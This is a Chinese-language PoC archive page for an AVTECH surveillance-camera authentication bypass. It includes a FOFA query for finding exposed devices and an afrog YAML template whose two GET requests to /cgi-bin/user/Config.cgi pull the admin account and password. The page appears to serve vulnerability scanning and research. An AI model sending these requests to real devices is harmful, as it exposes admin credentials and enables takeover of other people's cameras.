---
title: 'avtech-password-disclosure: AVTECH 视频监控设备认证绕过'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Avtech
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/disclosure/avtech-password-disclosure.yaml
biupoc_url: https://poc.biu.life/ti/_FHVjwuWGx0d3VqUEMiBYZASKksE4QzSWwo_T1HgLBrKZ2ELBzuHNziQ804Jxh6GLyeyl__IzjVR7DwkV4Isq94BidNDasB97nm_iSZO35tTKX4pk0U_eTEwXgg
references:
- https://qkl.seebug.org/vuldb/ssvid-92494
- https://www.exploit-db.com/exploits/40500
- https://github.com/advisories/GHSA-4cwg-hq24-8wr2
- https://nvd.nist.gov/vuln/detail/CVE-2025-34065
- https://s4e.io/tools/avtech-auth-bypass
- https://www.coresecurity.com/core-labs/advisories/avtech-dvr-multiple-vulnerabilities
- https://vulncheck.com/advisories/avtech-ipcamera-nvr-dvr-mulitple-vulns
- https://web.archive.org/web/20240810225729/https://www.search-lab.hu/advisories/126-AVTech-devices-multiple-vulnerabilities
- https://cloud.tencent.com/developer/article/2611351
- https://www.anquanke.com/post/id/298767
---

# avtech-password-disclosure: AVTECH 视频监控设备认证绕过

> 数据来源：[BiuPoC](https://poc.biu.life/ti/_FHVjwuWGx0d3VqUEMiBYZASKksE4QzSWwo_T1HgLBrKZ2ELBzuHNziQ804Jxh6GLyeyl__IzjVR7DwkV4Isq94BidNDasB97nm_iSZO35tTKX4pk0U_eTEwXgg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Avtech
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

视频监控设备存在认证绕过漏洞，攻击者可以通过发送特定的GET请求，获取到设备的管理员账号和密码。fofa: app="AVTECH-视频监控"

## PoC

```yaml
id: avtech-password-disclosure

info:
  name: AVTECH 视频监控设备认证绕过
  author: zan8in
  severity: critical
  verified: true
  description: |-
    视频监控设备存在认证绕过漏洞，攻击者可以通过发送特定的GET请求，获取到设备的管理员账号和密码。
    fofa: app="AVTECH-视频监控"
  reference:
    - https://www.seebug.org/vuldb/ssvid-92494
  tags: avtech,dvr,password-disclosure
  created: 2023/06/24

rules:
  r0:
    request:
      method: GET
      path: /cgi-bin/user/Config.cgi?.cab&action=get&category=Account.*
    expression: response.status == 200 && response.body.bcontains(b'Account.Maxuser=') && response.body.bcontains(b'Account.LocalPassword=')
  r1:
    request:
      method: GET
      path: /cgi-bin/user/Config.cgi?/nobody&action=get&category=Account.*
    expression: response.status == 200 && response.body.bcontains(b'Account.Maxuser=') && response.body.bcontains(b'Account.LocalPassword=')
expression: r0() || r1()
```

独立文件：[`pocs/2025/2025_avtech-password-disclosure-avtech-视频监控设备认证绕过.yaml`](../../pocs/2025/2025_avtech-password-disclosure-avtech-视频监控设备认证绕过.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/disclosure/avtech-password-disclosure.yaml
- https://qkl.seebug.org/vuldb/ssvid-92494
- https://www.exploit-db.com/exploits/40500
- https://github.com/advisories/GHSA-4cwg-hq24-8wr2
- https://nvd.nist.gov/vuln/detail/CVE-2025-34065
- https://s4e.io/tools/avtech-auth-bypass
- https://www.coresecurity.com/core-labs/advisories/avtech-dvr-multiple-vulnerabilities
- https://vulncheck.com/advisories/avtech-ipcamera-nvr-dvr-mulitple-vulns
- https://web.archive.org/web/20240810225729/https://www.search-lab.hu/advisories/126-AVTech-devices-multiple-vulnerabilities
- https://cloud.tencent.com/developer/article/2611351
- https://www.anquanke.com/post/id/298767
